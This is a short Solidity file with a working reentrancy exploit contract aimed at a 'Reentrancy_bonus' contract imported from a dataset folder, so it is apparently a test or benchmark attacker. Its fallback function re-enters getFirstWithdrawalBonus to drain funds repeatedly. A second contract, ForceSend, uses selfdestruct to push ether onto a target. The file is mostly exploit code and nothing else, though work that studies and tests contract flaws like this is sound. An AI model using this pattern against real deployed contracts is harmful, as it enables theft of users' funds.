pragma solidity ^0.4.24;

import "../dataset/reentrancy/reentrancy_bonus.sol";

contract ReentrancyBonusAttack {
    Reentrancy_bonus public victim;

    constructor(address _victim) public {
        victim = Reentrancy_bonus(_victim);
    }

    function attack() public {
        victim.getFirstWithdrawalBonus(address(this));
    }

    function () external payable {
        if (address(victim).balance >= 100) {
            victim.getFirstWithdrawalBonus(address(this));
        }
    }
}

contract ForceSend {
    constructor(address target) public payable {
        selfdestruct(target);
    }
}
